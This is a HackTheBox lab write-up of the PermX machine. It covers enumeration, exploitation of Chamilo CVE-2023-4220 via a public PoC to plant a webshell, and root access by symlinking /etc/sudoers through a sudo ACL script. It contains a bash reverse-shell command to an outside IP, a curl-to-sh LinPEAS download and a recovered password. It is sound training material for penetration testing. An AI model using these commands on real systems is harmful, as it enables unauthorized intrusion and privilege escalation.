---
title: "PermX HackTheBox Writeup: Chamilo RCE and Sudo Permission Abuse"
description: >-
  PermX HackTheBox Easy Linux machine writeup covering Subdomain Enumeration,
  Chamilo Exploitation, LINpeas enumeration system, Sudoers escalation privilege
  (permissions changed /etc/sudoers file), with
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - easy
  - permx
  - subdomain-enumeration
  - chamilo-exploitation
  - linpeas-enumeration-system
  - penetration-testing
  - privilege-escalation
---

# PermX

{% embed url="https://app.hackthebox.com/machines/PermX" %}

{% hint style="warning" %}
**Skills:**

* Subdomain Enumeration
* Chamilo Exploitation
* LINpeas enumeration system
* Sudoers escalation privilege (permissions changed /etc/sudoers file)
{% endhint %}

## Reconnaissance <a href="#reconnaissance" id="reconnaissance"></a>

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2244).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (1449).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.11.23 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (1450).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Use the extractPorts function to display open ports in a concise format and copy them to the clipboard.

<figure><img src="../../../.gitbook/assets/image (1451).png" alt="" width="563"><figcaption></figcaption></figure>

**Port Version Scan with Nmap:**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p80,22 10.10.11.23 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (1452).png" alt="" width="563"><figcaption></figcaption></figure>

To resolve domain names into IP addresses via DNS, insert the domain name associated with its IP address into the `/etc/hosts` file.

<figure><img src="../../../.gitbook/assets/image (1453).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1454).png" alt=""><figcaption></figcaption></figure>

**Searching possible directories with Gobuster:**

Using Gobuster to scan possible directories on the website with Medium directory listing file.

```bash
gobuster dir -u http://permx.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20
```

<figure><img src="../../../.gitbook/assets/image (1455).png" alt=""><figcaption></figcaption></figure>

**Directory search with Gobuster:**

Use **Gobuster** with a dictionary to find hidden access files.

```bash
gobuster dir -u http://permx.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 20 -x php,html,bk
```

<figure><img src="../../../.gitbook/assets/image (1456).png" alt=""><figcaption></figcaption></figure>

### Subdomain Enumeration

To enumerate the subdomains of a website using the Wfuzz tool via the console, you can use the following command:

{% code fullWidth="true" %}
```bash
wfuzz -c --hc=404,302,400 -t 20 -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-5000.txt -H "Host: FUZZ.permx.htb" http://permx.htb
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1457).png" alt=""><figcaption></figcaption></figure>

Make sure to update the `/etc/hosts` file to include the discovered subdomains:

<figure><img src="../../../.gitbook/assets/image (1458).png" alt="" width="563"><figcaption></figcaption></figure>

{% embed url="http://lms.permx.htb/" %}

<figure><img src="../../../.gitbook/assets/image (1459).png" alt=""><figcaption></figcaption></figure>

## Chamilo CMS Vulnerability:

Chamilo presents a vulnerability, identified as CVE-2023-4220, allowing remote code execution (RCE). To exploit this flaw, you can use the following script available on GitHub:

{% embed url="https://github.com/m3m0o/chamilo-lms-unauthenticated-big-upload-rce-poc" %}

#### Clone the GitHub repository:

```bash
git clone https://github.com/m3m0o/chamilo-lms-unauthenticated-big-upload-rce-poc
cd chamilo-lms-unauthenticated-big-upload-rce-poc
```

2. Perform a check to see if the vulnerability is present on the target:

```bash
python3 main.py -u http://example.com/chamilo -a scan
```

<figure><img src="../../../.gitbook/assets/image (1460).png" alt=""><figcaption></figcaption></figure>

### Webshell:

If the vulnerability is present, inject a **PHP webshell** into Chamilo:

```bash
python3 main.py -u http://lms.permx.htb/ -a webshell
```

<figure><img src="../../../.gitbook/assets/image (1462).png" alt=""><figcaption></figcaption></figure>

Once the webshell is injected, you will be able to execute commands on the target machine.

<figure><img src="../../../.gitbook/assets/image (1447).png" alt=""><figcaption></figcaption></figure>

### Reverse Shell:

To establish a reverse shell connection and gain access to the machine, run the following command from your terminal:

```url
bash -c "bash -i >%26 /dev/tcp/10.10.14.46/4444 0>%261"
```

Then listen on port 4444:

```bash
nc -nlvp 4444
```

<figure><img src="../../../.gitbook/assets/image (1448).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

**System Enumeration (**[**LinPEAS**](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS)**):**

We use Linpeas for privilege recognition:

```bash
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<figure><img src="../../../.gitbook/assets/image (1446).png" alt=""><figcaption></figcaption></figure>

**Discovery of a new user:**

During enumeration, we identified a new user named `mtz`.

<figure><img src="../../../.gitbook/assets/image (1442).png" alt=""><figcaption></figcaption></figure>

**Recovering a password:**

The following password was found:

<figure><img src="../../../.gitbook/assets/image (1443).png" alt=""><figcaption></figcaption></figure>

```bash
mtz:03F6lY3uXAP2bkW8
```

<figure><img src="../../../.gitbook/assets/image (1444).png" alt=""><figcaption></figcaption></figure>

#### Flag user.txt:

<figure><img src="../../../.gitbook/assets/image (1445).png" alt=""><figcaption></figcaption></figure>

### Sudoers:

By running the `sudo -l` command, we discover that we have the ability to run a script as **root**.

```bash
sudo -l
```

<figure><img src="../../../.gitbook/assets/image (2252).png" alt=""><figcaption></figcaption></figure>

This Bash script modifies a user's access permissions on a specific file using ACLs, after verifying the validity of the path and that the target is indeed a file.

<figure><img src="../../../.gitbook/assets/image (2246).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2247).png" alt=""><figcaption></figcaption></figure>

Finally, let's grant the mtz user read and write rights to the file

```bash
sudo /opt/acl.sh mtz rw /etc/sudoers
```

An error occurs because the file must be located in our `/home/mtz` directory

<figure><img src="../../../.gitbook/assets/image (2248).png" alt="" width="535"><figcaption></figcaption></figure>

To resolve a workaround could be to create a symbolic link from a system file to the `/home/mtz/` directory and run the script on this link.

```bash
ln -s /etc/sudoers /home/mtz/sudoers_link
sudo /opt/acl.sh mtz rw /home/mtz/sudoers_link
```

<figure><img src="../../../.gitbook/assets/image (2249).png" alt=""><figcaption></figcaption></figure>

We need to edit the "sudoers/\_link" file, which will update the sudoers file, to give full rights to the mtz user.

```bash
mtz ALL=(ALL:ALL) ALL
```

<figure><img src="../../../.gitbook/assets/image (2250).png" alt=""><figcaption></figcaption></figure>

### Flag root : ) <a href="#flag-root" id="flag-root"></a>

<figure><img src="../../../.gitbook/assets/image (2251).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (1417).png" alt="" width="563"><figcaption></figcaption></figure>
